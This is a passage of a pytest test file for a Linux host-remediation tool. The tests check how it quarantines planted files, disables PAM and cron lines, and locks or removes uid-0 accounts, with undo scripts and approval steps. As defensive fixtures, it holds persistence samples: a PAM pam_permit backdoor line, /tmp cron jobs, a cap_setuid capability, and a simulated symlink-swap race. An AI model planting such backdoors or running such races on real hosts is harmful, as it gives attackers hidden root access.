        )
        (tmp_path / "q" / "plan-p" / "1").chmod(0o600)  # root reads it anyway; this sandbox is not root
        ran = _run(undo, tmp_path)
        assert ran.returncode == 0 and target.read_bytes() == b"changed"

    def test_a_reinstall_that_fails_leaves_the_file_as_it_was(self, tmp_path):
        target = tmp_path / "etc-file"
        target.write_bytes(b"changed")
        step = _file_step("restore_pkg", target, manager="dpkg", package="x")
        fix, _ = scripts("plan-f", "h1", [step], folder_root=str(tmp_path / "q"))
        ran = _run(fix, tmp_path, apt_get="#!/bin/sh\nexit 100\n")
        assert ran.returncode == 1 and "could not be reinstalled" in ran.stdout and target.read_bytes() == b"changed"

    def test_accounts_capabilities_and_units_are_changed_and_undone(self, tmp_path):
        tool = tmp_path / "py"
        tool.write_text("x")
        steps = [{"op": "lock", "account": "toor", "uid": "1234", "locked": "no", "expiry": "-"},
                 {"op": "primary", "account": "ops", "gid": "27", "new_gid": "100"},
                 {"op": "leave", "account": "svc", "group": "sudo", "member": "yes", "primary": "-", "new_gid": "100"},
                 _file_step("caps", tool, caps="cap_setuid=ep"),
                 {"op": "unit", "unit": "vsftpd.service", "enabled": "enabled", "active": "active"}]  # fmt: skip
        fix, undo = scripts("plan-a", "h1", steps, folder_root=str(tmp_path / "q"))
        state = tmp_path / "gid"  # the stubs keep the primary group usermod sets, as the host would
        accounts = {"usermod": f'#!/bin/sh\necho "usermod $*" >> "$LOG"\n[ "$1" = -g ] && echo "$2" > {state}\nexit 0\n',
                    "id": f'#!/bin/sh\n[ "$1" = -u ] && echo 1234\n[ "$1" = -g ] && {{ cat {state} 2>/dev/null || echo 27; }}\nexit 0\n'}  # fmt: skip
        assert _run(fix, tmp_path, **accounts).returncode == 0
        log = (tmp_path / "tools.log").read_text().splitlines()
        assert log == ["usermod -L -- toor", "usermod -e 1 -- toor", "usermod -g 100 -- ops", "gpasswd -d svc sudo",
                       "setcap -r ./py", "systemctl disable --now -- vsftpd.service"]  # fmt: skip
        (tmp_path / "tools.log").unlink()
        assert _run(undo, tmp_path, rooted=True, **accounts).returncode == 0
        log = (tmp_path / "tools.log").read_text().splitlines()
        assert log == ["systemctl enable -- vsftpd.service", "systemctl start -- vsftpd.service",
                       "setcap cap_setuid=ep ./py", "gpasswd -a svc sudo", "usermod -g 27 -- ops",
                       "usermod -U -- toor", "usermod -e  -- toor"]  # fmt: skip

    def test_a_pam_module_still_loaded_is_not_moved(self, tmp_path):
        module = tmp_path / "pam_x.so"
        module.write_text("elf")
        step = _file_step("quarantine", module, unit="-", running="-", enabled="-", active="-", pam="pam_x.so")
        fix, _ = scripts("plan-m", "h1", [step], folder_root=str(tmp_path / "q"))
        ran = _run(fix.replace("/etc/pam.d/*", f"{tmp_path}/pamd/*"), tmp_path)
        assert ran.returncode == 0 and not module.exists(), "no PAM folder here: nothing loads it"
        module.write_text("elf")
        (tmp_path / "pamd").mkdir()
        (tmp_path / "pamd" / "login").write_text("auth required pam_x.so\n")
        step = _file_step("quarantine", module, unit="-", running="-", enabled="-", active="-", pam="pam_x.so")
        fix, _ = scripts("plan-n", "h1", [step], folder_root=str(tmp_path / "q"))
        ran = _run(fix.replace("/etc/pam.d/*", f"{tmp_path}/pamd/*"), tmp_path)
        assert "a PAM line still loads it" in ran.stdout and module.exists()

    def test_a_package_is_reinstalled_at_its_installed_version(self):
        fix, _ = scripts("plan-v", "h1", [{"op": "restore_pkg", "path": "/usr/lib/x.so", "inode": "1:2", "sha256": "a" * 64,
                                            "manager": "dpkg", "package": "libx", "mode": "644", "uid": "0", "gid": "0"}])  # fmt: skip
        assert '"$6=$ver"' in fix and "dpkg-query -W -f='${Version}'" in fix

    def test_a_quarantine_folder_that_is_not_roots_own_stops_everything(self, tmp_path):
        target = tmp_path / "tool"
        target.write_text("x")
        (tmp_path / "q").symlink_to(tmp_path)
        step = _file_step("quarantine", target, unit="-", running="-", enabled="-", active="-")
        fix, _ = scripts("plan-z", "h1", [step], folder_root=str(tmp_path / "q"))
        ran = _run(fix, tmp_path)
        assert ran.returncode == 3 and target.exists()


# --- the planner, from the check's answers to steps -----------------------------------------------


class TestSteps:
    def _plan(self, actions, stdout, host=None):
        plan = host_fix._Plan(PLAN, host or _Host())
        numbers = {r: n for n, r in enumerate(dict.fromkeys(r for a in actions for r in host_fix._requests(a)), 1)}
        host_fix._steps(plan, {"actions": actions, "manual": []}, stdout, numbers)
        return plan

    def test_a_packaged_file_is_never_quarantined_and_a_link_never_chmodded(self, tmp_path):
        target = tmp_path / "x"
        target.write_text("x")
        actions = [{"action": "quarantine", "path": str(target), "finding": "f1", "rule": "persistence.unowned_autorun"},
                   {"action": "drop_world_write", "path": "/l", "finding": "f2", "rule": "integrity.writable_file"},
                   {"action": "quarantine", "path": "/gone", "finding": "f3", "rule": "persistence.unowned_autorun"}]  # fmt: skip
        stdout = "\n".join([_t_line(1, _seen(target, package="dpkg:x")),
                            "\t".join(["T", "2", "l", "777", "0", "0", "1:2", "-", "yes", "-", "-", "dpkg:y", "1:1", "no"]), "M\t3"])  # fmt: skip
        plan = self._plan(actions, stdout)
        assert plan.steps == [] and any("never quarantines a package's file" in n for n in plan.notes)
        assert any("a link" in n for n in plan.notes) and any("no longer there" in n for n in plan.notes)

    def test_posture_never_disables_its_own_key_or_locks_its_own_accounts(self, tmp_path):
        blob = base64.b64encode(os.urandom(51)).decode()
        keys = tmp_path / "authorized_keys"
        keys.write_text(f"ssh-ed25519 {blob} posture\n")
        fingerprint = triage._fingerprint(blob)
        actions = [{"action": "edit_file", "edit": "key", "accounts": ["root"], "key": fingerprint, "finding": "f1",
                    "rule": "triage.root_ssh_key"},
                   {"action": "lock_account", "account": "posture-scan", "finding": "f2", "rule": "triage.uid0_account"}]  # fmt: skip
        stdout = f"A\t1\t0\t0\t/bin/bash\tno\t-\t{base64.b64encode(b'/root').decode()}\n{_r_line(1, keys)}\nA\t2\t0\t0\t/bin/sh\tno\t-\tx"
        host = _Host()
        host.login_keys = (fingerprint,)
        plan = self._plan(actions, stdout, host)
        assert plan.steps == [] and any("posture itself logs in with this key" in n for n in plan.notes)
        assert any("an account posture itself uses" in n for n in plan.notes)
        host.login_keys = None
        assert any("cannot tell which key" in n for n in self._plan(actions[:1], stdout, host).notes)

    def test_removal_is_planned_only_for_an_account_that_still_has_user_id_0(self):
        actions = [{"action": "remove_uid0_account", "account": "svcmaint", "finding": "f1", "rule": "triage.uid0_account"},
                   {"action": "remove_uid0_account", "account": "ops", "finding": "f2", "rule": "triage.uid0_account"},
                   {"action": "remove_uid0_account", "account": "posture-scan", "finding": "f3", "rule": "triage.uid0_account"}]  # fmt: skip
        stdout = "A\t1\t0\t0\t/bin/bash\tno\t-\tx\nA\t2\t1000\t1000\t/bin/bash\tno\t-\tx\nA\t3\t0\t0\t/bin/sh\tno\t-\tx"
        plan = self._plan(actions, stdout)
        assert [(s["op"], s["account"], s["findings"]) for s in plan.steps] == [("remove_uid0", "svcmaint", ["f1"])]
        assert any(n.startswith("ops:") and "no longer" in n for n in plan.notes)
        assert any(n.startswith("posture-scan:") and "posture itself uses" in n for n in plan.notes)

    def test_one_path_gets_one_change_crediting_every_finding(self, tmp_path):
        target = tmp_path / "pam_unix.so"
        target.write_text("x")
        seen = _t_line(1, _seen(target, package="dpkg:libpam-modules"))
        actions = [{"action": "restore_package_file", "path": str(target), "finding": "f1", "rule": "integrity.modified_package_file"},
                   {"action": "restore_package_file", "path": str(target), "finding": "f2", "rule": "persistence.unowned_autorun"},
                   {"action": "drop_world_write", "path": str(target), "finding": "f3", "rule": "integrity.mode_drift"}]  # fmt: skip
        plan = self._plan(actions, seen)
        (step,) = plan.steps
        assert step["op"] == "restore_pkg" and step["findings"] == ["f1", "f2"]
        assert plan.notes == ["libpam-modules: reinstalled at its installed version; when the archive no longer offers "
                              "that version, upgraded to the version it offers (with any of its dependencies that version "
                              "needs)"]  # fmt: skip

    def test_a_pam_module_is_moved_after_its_lines_are_out(self, tmp_path):
        pam_dir = tmp_path / "pam.d"
        pam_dir.mkdir()
        module = tmp_path / "pam_planted.so"
        module.write_text("elf")
        actions = [
            {
                "action": "edit_file",
                "edit": "pam",
                "path": str(module),
                "finding": "f1",
                "rule": "persistence.unowned_autorun",
            }
        ]
        common = pam_dir / "common-auth"
        common.write_text(
            f"auth optional {module}\nauth [success=1 default=ignore] pam_unix.so\n"
            "auth requisite pam_deny.so\nauth required pam_permit.so\n"
        )
        stdout = "\n".join([_r_line(1, common).replace(base64.b64encode(str(common).encode()).decode(),
                                                     base64.b64encode(b"/etc/pam.d/common-auth").decode()),
                            _t_line(2, _seen(module))])  # fmt: skip
        plan = self._plan(actions, stdout)
        assert [s["op"] for s in plan.steps] == ["edit", "quarantine"] and plan.steps[1]["path"] == str(module)

    def test_modes_change_before_an_account_change_rewrites_the_password_file(self, tmp_path):
        passwd = tmp_path / "passwd"
        passwd.write_text("root:x:0:0::/root:/bin/bash\n")
        actions = [{"action": "primary_group_users", "account": "ops", "group": "sudo", "finding": "f1", "rule": "triage.admin_primary_group"},
                   {"action": "drop_world_write", "path": str(passwd), "finding": "f2", "rule": "integrity.mode_drift"}]  # fmt: skip
        stdout = "G\t1\t27\t27\tno\t100\n" + _t_line(2, _seen(passwd))
        assert [s["op"] for s in self._plan(actions, stdout).steps] == ["chmod", "primary"]

    def test_a_unit_file_over_a_packaged_unit_is_moved_and_the_packaged_unit_runs_on(self, tmp_path):
        unit = tmp_path / "ssh.service"
        unit.write_text("[Service]\n")
        seen = {**_seen(unit), "shadows": "yes"}
        actions = [{"action": "quarantine", "path": f"/etc/systemd/system/{unit.name}", "finding": "f1",
                    "rule": "persistence.unowned_autorun"}]  # fmt: skip
        (step,) = self._plan(actions, _t_line(1, seen)).steps
        assert step["how"] == "shadow" and step["unit"] == "ssh.service"

    def test_the_approver_s_diff_is_linear(self, tmp_path):
        import time

        lines = [f"# {i}" if i % 2 else "* * * * * root /tmp/x" for i in range(60000)]
        old = "\n".join(lines).encode()
        new = linux_edits.cron(old, "/etc/crontab", hashlib.sha256(b"* * * * * root /tmp/x").hexdigest()[:16], PLAN)
        started = time.monotonic()
        shown = host_fix._diff("/etc/crontab", old, new)
        assert time.monotonic() - started < 2 and "more lines" in shown

    def test_edits_of_one_file_are_one_step_with_a_diff(self, tmp_path):
        crontab = tmp_path / "crontab"
        lines = ["* * * * * root /tmp/a", "* * * * * root /tmp/b"]
        crontab.write_text("\n".join(lines) + "\n")
        actions = [{"action": "edit_file", "edit": "cron", "path": str(crontab), "finding": f"f{i}", "rule": "triage.cron_temp_path",
                    "line": hashlib.sha256(line.encode()).hexdigest()[:16]} for i, line in enumerate(lines)]  # fmt: skip
        plan = self._plan(actions, _r_line(1, crontab))
        (step,) = plan.steps
        assert step["op"] == "edit" and step["findings"] == ["f0", "f1"]
        assert base64.b64decode(step["new_base64"]).count(linux_edits.mark(PLAN)) == 2
        assert plan.changes and plan.changes[0].count("+# disabled by CrowdSentinel posture") == 2


# --- plan, approve, apply, undo -------------------------------------------------------------------


@pytest.fixture
def planning(configured_home, monkeypatch, tmp_path):
    from src.posture import scanning
    from src.posture.executors.runner import HostResult, RunOutcome
    from src.posture.inventory.models import Host
    from src.posture.service import ServiceContext

    ctx = ServiceContext.from_env(now=lambda: NOW)
    config_file = ctx.home.config_dir / "posture.yaml"
    document = yaml.safe_load(config_file.read_text())
    document["remediation"] = {"enabled": True, "max_fail_percentage": 0}
    config_file.write_text(yaml.safe_dump(document))
    host = Host(name="h1", host_id="h1", fqdn=None, addresses=("192.0.2.1",), groups=(), asset_class="unknown",
                connection=None, connect_target="192.0.2.1", patch_user="patch", patch_key=True)  # fmt: skip
    selection = type(
        "Sel", (), {"result": type("R", (), {"selector": type("S", (), {"raw": "all"})(), "in_scope": ()})()}
    )()
    monkeypatch.setattr(scanning, "_select", lambda c, s, a: selection)
    monkeypatch.setattr(scanning, "scan_plan", lambda c, sel, a, windows=False, freebsd=False: ((host,), []))
    monkeypatch.setattr(scanning, "_refused", lambda result: [])
    target = tmp_path / "planted"
    target.write_text("x")
    target.chmod(0o4755)
    findings = [_finding("integrity.unowned_suid", str(target))]
    monkeypatch.setattr(host_fix, "findings_query", lambda c, f: {"findings": findings, "returned": 1, "total": 1})
    for module in (host_fix, apply):
        monkeypatch.setattr(module, "_sha256", lambda content: "cd" * 32)
        monkeypatch.setattr(module, "read_limited", lambda path: b"scope")
    runs = []

    def fake_run(context, sel, playbook, batch, actor, extravars, identity="scan", inputs=None, timeouts=None):
        runs.append({"playbook": playbook, "identity": identity, "inputs": dict(inputs or {}), "extravars": extravars})
        if playbook == "remediate_hostfix_check.yml":
            outputs = {"h1": {"targets": {"stdout": _t_line(1, _seen(target)) + "\nQ\t1\n", "rc": 0}}}
        else:
            outputs = {"h1": {"script_matches": {"rc": 0}, "fix": {"rc": 0, "stdout": "posture: host fixes done"}}}
        return RunOutcome(f"20261122T16{len(runs):04d}Z-0000abcd", playbook, "successful", 0, (HostResult("h1", "ok"),), (),
                          outputs), None  # fmt: skip

    monkeypatch.setattr(host_fix, "_recorded_run", fake_run)
    monkeypatch.setattr(apply, "_recorded_run", fake_run)
    return ctx, runs


def test_plan_approve_apply_and_an_undo_plan_approved_again(planning):
    from src.posture.config.loader import load_posture_config
    from src.posture.remediation.rollback import make_rollback

    ctx, runs = planning
    result = host_fix.make_host_fix_plan(ctx, "all", "alice", Criteria())
    (entry,) = result["plan"]["hosts"]
    assert result["plan"]["kind"] == "hostfix" and entry["status"] == "ready" and runs[0]["identity"] == "patch"
    assert runs[0]["inputs"]["hostfix-0.txt"].decode().startswith("F\t")
    assert result["plan"]["scan_layers"] == ["integrity"]
    assert (
        entry["script_sha256"] == hashlib.sha256(entry["script"].encode()).hexdigest()
        and "chmod_if 1" in entry["script"]
    )
    assert "mode_back 1" in entry["undo"] and plans.load(ctx.home, result["plan_id"])[1] == result["sha256"]
    policy = load_posture_config(ctx.home).config.remediation
    plans.approve(ctx.home, result["plan_id"], result["sha256"], "bob", NOW, policy)
    done = apply.apply_plan(ctx, result["plan_id"], "carol")
    assert runs[-1]["playbook"] == "remediate_config_apply.yml" and runs[-1]["inputs"] == {
        "h1.sh": entry["script"].encode()
    }
    assert done["hosts"][0]["status"] == "applied"
    undo = make_rollback(ctx, result["plan_id"], "carol")
    (back,) = undo["plan"]["hosts"]
    assert undo["plan"]["mode"] == "undo" and back["script"] == entry["undo"] and back["undo"] == entry["script"]
    assert plans.status(ctx.home, undo["plan_id"], NOW, policy)["state"] == "pending_approval", "approved again"


def test_the_undo_runs_backwards(tmp_path):
    program, unit = tmp_path / "prog", tmp_path / "x.service"
    for path in (program, unit):
        path.write_text("x")
    steps = [_file_step("quarantine", unit, unit="-", running="-", enabled="-", active="-"),
             _file_step("quarantine", program, unit="-", running="-", enabled="-", active="-")]  # fmt: skip
    _fix, undo = scripts("plan-u", "h1", steps)
    assert undo.index("put_back 2 ") < undo.index("put_back 1 "), "the program comes back before the unit that runs it"


def test_mcp_withholds_both_scripts():
    from src.posture.tools.remediation import _without_scripts

    shown = _without_scripts({"plan": {"hosts": [{"name": "h1", "script": "a\nb\n", "undo": "c\n"}]}})
    (entry,) = shown["plan"]["hosts"]
    assert entry["script"] is None and entry["undo"] is None and entry["undo_lines"] == 1


def test_the_inventory_names_the_keys_posture_logs_in_with(tmp_path):
    from src.posture.inventory.ansible_source import _login_keys

    key = tmp_path / "id"
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(key)], check=True)
    printed = subprocess.run(["ssh-keygen", "-lf", f"{key}.pub"], capture_output=True, text=True).stdout.split()[1]
    assert _login_keys({"ansible_ssh_private_key_file": str(key)}) == (printed,)
    assert _login_keys({"ansible_ssh_private_key_file": str(tmp_path / "no-pub")}) is None
    assert _login_keys({}) is None


# --- review round 2: a move never redirected, nothing loaded moved, no lockout ----------------------


class TestRoundTwo:
    def test_a_folder_swapped_for_a_link_after_the_check_never_sends_the_move_elsewhere(self, tmp_path):
        """alice owns the folder of the program posture quarantines and swaps it for a link to a folder
        of root's between the fix's check and its move (here exactly then: the step that stops the
        program's processes does the swap): the move happens inside the folder posture checked."""
        home, victim = tmp_path / "home", tmp_path / "etc"
        home.mkdir()
        victim.mkdir()
        (victim / "passwd").write_text("root:x:0:0::/root:/bin/bash\n")
        srv = home / "srv"
        srv.mkdir()
        (srv / "passwd").write_text("root:x:0:0::/root:/bin/bash\n")  # the same bytes as root's file
        step = _file_step("quarantine", srv / "passwd", unit="-", running="exe", enabled="-", active="-")
        fix, _ = scripts("plan-r", "h1", [step], folder_root=str(tmp_path / "q"))
        swap = f"mv -T -- {srv} {home}/srv.real && ln -s -- {victim} {srv}"
        fix = fix.replace("stop_running() {", f"stop_running() {{ {swap}; return 0; }}\nstop_running_on_a_host() {{", 1)
        ran = _run(fix, tmp_path)
        assert "posture: 1 done" in ran.stdout, ran.stdout + ran.stderr
        assert (victim / "passwd").exists(), "root's file is never the one moved"
        assert not (home / "srv.real" / "passwd").exists(), "alice's program, in the folder posture checked, is"

    def test_a_folder_already_swapped_is_left_and_a_folder_mode_is_changed_from_inside_it(self, tmp_path):
        mine, other = tmp_path / "mine", tmp_path / "other"
        mine.mkdir()
        other.mkdir()
        mine.chmod(0o777)
        info = os.lstat(mine)
        step = {"op": "chmod", "path": str(mine), "inode": f"{info.st_dev}:{info.st_ino}", "sha256": "-", "mode": "777",
                "uid": str(info.st_uid), "gid": str(info.st_gid), "change": "go-w"}  # fmt: skip
        fix, undo = scripts("plan-f", "h1", [step], folder_root=str(tmp_path / "q"))
        assert "posture: 1 done" in _run(fix, tmp_path).stdout and stat.S_IMODE(mine.stat().st_mode) == 0o755
        assert "posture: 1 done" in _run(undo, tmp_path, rooted=True).stdout
        assert stat.S_IMODE(mine.stat().st_mode) == 0o777
        (mine / "x").write_text("x")
        planned = _file_step("quarantine", mine / "x", unit="-", running="-", enabled="-", active="-")
        mine.rename(tmp_path / "mine.real")
        mine.symlink_to(other)  # swapped before the fix runs
        (other / "x").write_text("x")
        ran = _run(scripts("plan-g", "h1", [planned], folder_root=str(tmp_path / "q"))[0], tmp_path)
        assert "its folder is not the one the plan saw" in ran.stdout and (other / "x").exists()

    def test_a_pam_module_loaded_through_a_link_is_never_moved(self, tmp_path):
        vendor, security, pamd = tmp_path / "opt", tmp_path / "security", tmp_path / "pamd"
        for folder in (vendor, security, pamd):
            folder.mkdir()
        module = vendor / "pam_vendor2fa.so"
        module.write_text("elf")
        (security / "pam_vendor2fa.so").symlink_to(module)
        (pamd / "common-auth").write_text("auth required pam_vendor2fa.so\n")
        step = _file_step("quarantine", module, unit="-", running="-", enabled="-", active="-", pam=str(module))
        fix, _ = scripts("plan-l", "h1", [step], folder_root=str(tmp_path / "q"))
        fix = fix.replace("/etc/pam.d/*", f"{pamd}/*").replace("for d in /lib/security ", f"for d in {security} ")
        assert "a PAM line still loads it" in _run(fix, tmp_path).stdout and module.exists()
        (pamd / "common-auth").write_text("auth required pam_unix.so\n")
        assert "posture: 1 done" in _run(fix, tmp_path).stdout and not module.exists(), "loaded by nothing: moved"

    def test_a_file_swapped_for_a_fifo_never_hangs_the_fix(self, tmp_path):
        tool = tmp_path / "tool"
        tool.write_text("x")
        tool.chmod(0o4755)
        step = _file_step("chmod", tool, change="u-s,g-s")
        tool.unlink()
        os.mkfifo(tool)
        fix, _ = scripts("plan-p", "h1", [step], folder_root=str(tmp_path / "q"))
        ran = _run(fix, tmp_path)  # times out (60 s) if the fix opens the FIFO
        assert "changed since the plan" in ran.stdout

    def test_a_pam_line_is_disabled_only_when_everyone_with_a_password_still_gets_in(self):
        login, su = b"auth include common-auth\n", b"auth sufficient pam_rootok.so\nauth include common-auth\n"
        jumps = (
            b"auth [success=1 default=1] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\n"
        )
        files = {"/etc/pam.d/login": login, "/etc/pam.d/su": su, "/etc/pam.d/common-auth": jumps}
        assert linux_edits._routes(files), "posture's judge finds the way in"
        assert linux_edits.pam_route(files, "/etc/pam.d/common-auth", "plan-x") is None, (
            "disabling any one line locks everyone out, or leaves the way in: a person changes the control"
        )
        planted = b"auth sufficient pam_permit.so\nauth [success=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\nauth required pam_permit.so\n"
        changed = linux_edits.pam_route(
            {**files, "/etc/pam.d/common-auth": planted}, "/etc/pam.d/common-auth", "plan-x"
        )
        lines = changed["/etc/pam.d/common-auth"].decode().splitlines()
        assert lines[0].startswith("# disabled by CrowdSentinel posture") and not any(
            line.startswith("#") for line in lines[1:]
        )

    def test_a_user_unit_never_stops_the_system_unit_of_its_name_nor_counts_as_shadowing_it(self, tmp_path):
        unit = tmp_path / "user.service"
        unit.write_text("[Service]\n")
        seen = {**_seen(unit), "enabled": "enabled", "active": "active"}
        action = {"action": "quarantine", "path": "/etc/systemd/user/ssh.service", "finding": "f1",
                  "rule": "persistence.unowned_autorun"}  # fmt: skip
        plan = host_fix._Plan(PLAN, _Host())
        host_fix._file_step(plan, action, seen)
        assert plan.steps[0]["unit"] == "-"
        check = (Path(host_fix.__file__).parents[1] / "ansible/playbooks/remediate_hostfix_check.yml").read_text()
        assert 'case "$2" in /etc/systemd/system/*|/run/systemd/system/*)' in check

    def test_a_root_patch_account_needs_no_sudo_rule_kept(self):
        import inspect

        assert (
            'keep = plan.host.patch_user if plan.host.patch_user not in (None, "root") else None'
            in inspect.getsource(host_fix._sudo_edit)
        )


class TestRoundThree:
    LOGIN = b"auth include common-auth\naccount include common-account\n"
    SU = b"auth sufficient pam_rootok.so\nauth include common-auth\n"

    def _files(self, common: bytes) -> dict[str, bytes]:
        return {"/etc/pam.d/login": self.LOGIN, "/etc/pam.d/su": self.SU, "/etc/pam.d/common-auth": common}

    def test_a_second_password_module_never_stands_in_for_the_first(self):
        """On an sssd host a local account is not sssd's: disabling pam_unix would lock root out."""
        jumps = (b"auth [success=2 default=2] pam_unix.so nullok\nauth [success=1 default=ignore] pam_sss.so use_first_pass\n"
                 b"auth requisite pam_deny.so\nauth required pam_permit.so\n")  # fmt: skip
        assert linux_edits._routes(self._files(jumps)), "the judge finds the way in"
        assert linux_edits.pam_route(self._files(jumps), "/etc/pam.d/common-auth", "plan-x") is None
        planted = (b"auth sufficient pam_permit.so\nauth [success=2 default=ignore] pam_unix.so\n"
                   b"auth [success=1 default=ignore] pam_sss.so use_first_pass\nauth requisite pam_deny.so\nauth required pam_permit.so\n")  # fmt: skip
        changed = linux_edits.pam_route(self._files(planted), "/etc/pam.d/common-auth", "plan-x")
        assert changed["/etc/pam.d/common-auth"].startswith(b"# disabled by CrowdSentinel posture"), (
            "the planted line goes"
        )

    def test_a_pam_module_edit_never_locks_out_password_logins(self):
        only = b"auth [success=1 default=ignore] pam_unix2.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\n"
        assert linux_edits.pam(self._files(only), "/lib/x86_64-linux-gnu/security/pam_unix2.so", "plan-x") is None
        optional = b"auth optional pam_planted.so\nauth [success=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\nauth required pam_permit.so\n"
        assert linux_edits.pam(self._files(optional), "/lib/x86_64-linux-gnu/security/pam_planted.so", "plan-x")

    def test_a_stack_the_judge_cannot_follow_is_never_taken_as_safe(self, monkeypatch):
        from src.posture.scanners import logins

        planted = b"auth sufficient pam_permit.so\nauth [success=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\nauth required pam_permit.so\n"
        real = logins.judge
        monkeypatch.setattr(logins, "judge", lambda *a: (*real(*a)[:2], ["a stack longer than posture follows"]))
        assert linux_edits.pam_route(self._files(planted), "/etc/pam.d/common-auth", "plan-x") is None
        assert linux_edits.pam(self._files(planted), "/usr/lib/x/pam_permit.so", "plan-x") in ({}, None)

    def test_every_quarantine_checks_pam_whatever_title_the_finding_has(self, tmp_path):
        program = tmp_path / "audit.sh"
        program.write_text("#!/bin/sh\n")
        (tmp_path / "pamd").mkdir()
        (tmp_path / "pamd" / "sshd").write_text(f"session required pam_exec.so {program}\n")
        seen = _seen(program)
        action = {"action": "quarantine", "path": str(program), "finding": "f1", "rule": "triage.cron_unowned"}
        plan = host_fix._Plan(PLAN, _Host())
        host_fix._file_step(plan, action, seen)
        fix, _ = scripts("plan-c", "h1", plan.steps, folder_root=str(tmp_path / "q"))
        ran = _run(fix.replace("/etc/pam.d/*", f"{tmp_path}/pamd/*"), tmp_path)
        assert "a PAM line still loads it" in ran.stdout and program.exists()


class TestRoundFour:
    def test_ubuntu_s_stack_keeps_its_jumps_when_a_module_line_goes(self):
        """pam-auth-update's Primary block with a second module: success=2 must still land on
        pam_permit, not past it on pam_cap (which ignores most accounts)."""
        common = (b"auth [success=2 default=ignore] pam_unix.so nullok\nauth [success=1 default=ignore] pam_vendor.so\n"
                  b"auth requisite pam_deny.so\nauth required pam_permit.so\nauth optional pam_cap.so\n")  # fmt: skip
        files = {"/etc/pam.d/login": b"auth include common-auth\n", "/etc/pam.d/common-auth": common}
        bare = {**files, "/etc/pam.d/common-auth": linux_edits._disable(linux_edits._lines(common), {1}, PLAN)}
        assert not linux_edits._safe(files, bare), "a bare comment: pam_unix's success jumps past pam_permit"
        changed = linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN)
        assert changed["/etc/pam.d/common-auth"].split(b"\n")[1:3] == [
            linux_edits.mark(PLAN) + b"auth [success=1 default=ignore] pam_vendor.so",
            b"auth [default=ignore] pam_permit.so"]  # fmt: skip

    def test_a_mode_is_put_back_on_an_account_file_an_account_change_wrote_anew(self, tmp_path, monkeypatch):
        from src.posture.remediation import host_fix_script

        passwd = tmp_path / "passwd"
        passwd.write_text("root:x:0:0::/root:/bin/sh\n")
        passwd.chmod(0o646)
        monkeypatch.setattr(host_fix_script, "ACCOUNT_FILES", (str(passwd),))
        steps = [_file_step("chmod", passwd, change="o-w"), {"op": "lock", "account": "toor", "uid": "1234",
                                                              "locked": "no", "expiry": "-"}]  # fmt: skip
        fix, undo = host_fix_script.scripts("plan-w", "h1", steps, folder_root=str(tmp_path / "q"))
        accounts = {"usermod": '#!/bin/sh\necho "usermod $*" >> "$LOG"\nexit 0\n', "id": "#!/bin/sh\necho 1234\n"}
        assert _run(fix, tmp_path, **accounts).returncode == 0 and stat.S_IMODE(passwd.stat().st_mode) == 0o644
        rewritten = tmp_path / "passwd.new"  # usermod writes the file anew: a new inode, the same mode
        rewritten.write_text(passwd.read_text())
        rewritten.chmod(0o644)
        os.replace(rewritten, passwd)
        ran = _run(undo, tmp_path, rooted=True, **accounts)
        assert "posture: 1 done" in ran.stdout and stat.S_IMODE(passwd.stat().st_mode) == 0o646, ran.stdout


class TestRoundFive:
    BASE = {"/etc/pam.d/common-auth": b"auth [success=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\nauth required pam_permit.so\n",
            "/etc/pam.d/common-account": b"account [success=1 new_authtok_reqd=done default=ignore] pam_unix.so\n"
                                         b"account requisite pam_deny.so\naccount required pam_permit.so\n",
            "/etc/pam.d/common-session": b"session required pam_unix.so\n"}  # fmt: skip

    def test_a_service_s_only_account_module_is_never_removed(self):
        """sshd runs the account stack for a key login too: with no module that can let anyone through,
        libpam refuses everyone, posture included."""
        sshd = b"@include common-auth\naccount required pam_tacplus.so server=192.0.2.5\n@include common-session\n"
        files = {**self.BASE, "/etc/pam.d/sshd": sshd}
        assert linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_tacplus.so", PLAN) is None
        beside = {**self.BASE, "/etc/pam.d/sshd": b"@include common-auth\n@include common-account\n@include common-session\n"
                                                  b"session optional pam_exec.so /usr/local/bin/x.sh\n"}  # fmt: skip
        assert list(linux_edits.pam(beside, "/usr/local/bin/x.sh", PLAN)) == ["/etc/pam.d/sshd"]

    def test_a_continued_module_line_is_disabled_whole(self):
        common = b"auth optional pam_planted.so \\\n\t\tdebug\n" + self.BASE["/etc/pam.d/common-auth"]
        files = {**self.BASE, "/etc/pam.d/common-auth": common, "/etc/pam.d/login": b"@include common-auth\n"}
        lines = linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_planted.so", PLAN)["/etc/pam.d/common-auth"]
        assert lines.split(b"\n")[:3] == [linux_edits.mark(PLAN) + b"auth optional pam_planted.so \\",
                                          linux_edits.mark(PLAN) + b"\t\tdebug", b"auth [default=ignore] pam_permit.so"]  # fmt: skip

    def test_a_failed_reinstall_is_never_reported_done_and_an_upgrade_is_never_undone_over(self):
        fix, undo = scripts("plan-v", "h1", [{"op": "restore_pkg", "path": "/usr/lib/x.so", "inode": "1:2", "sha256": "a" * 64,
                                              "manager": "dpkg", "package": "libx", "mode": "644", "uid": "0", "gid": "0"}])  # fmt: skip
        assert "rc=$?; how=installed" in fix and '[ "$rc" -ne 0 ] || [ ! -e "$2" ]' in fix
        assert 'mark "$1" "upgraded"' in fix and "never written over the newer package" in undo
        assert "apt-get install --only-upgrade -y -q" in fix, "--reinstall can only reinstall the installed version"
        assert "if grep -q -E 'cannot be downloaded" in fix, "apt says it cannot be downloaded and exits 0 (seen live)"


class TestRoundSix:
    @pytest.mark.parametrize("sshd", [
        b"@include common-auth\naccount required pam_nologin.so\naccount required pam_tacplus.so server=x\n",
        b"@include common-auth\naccount sufficient pam_tacplus.so server=x\naccount required pam_deny.so\n",
    ], ids=["nologin-left", "deny-left"])  # fmt: skip
    def test_an_account_stack_is_judged_as_libpam_runs_it(self, sshd):
        """pam_nologin ignores most logins and pam_deny refuses: neither lets anyone through alone."""
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": sshd}
        assert linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_tacplus.so", PLAN) is None

    def test_only_an_optional_account_module_goes_by_itself(self):
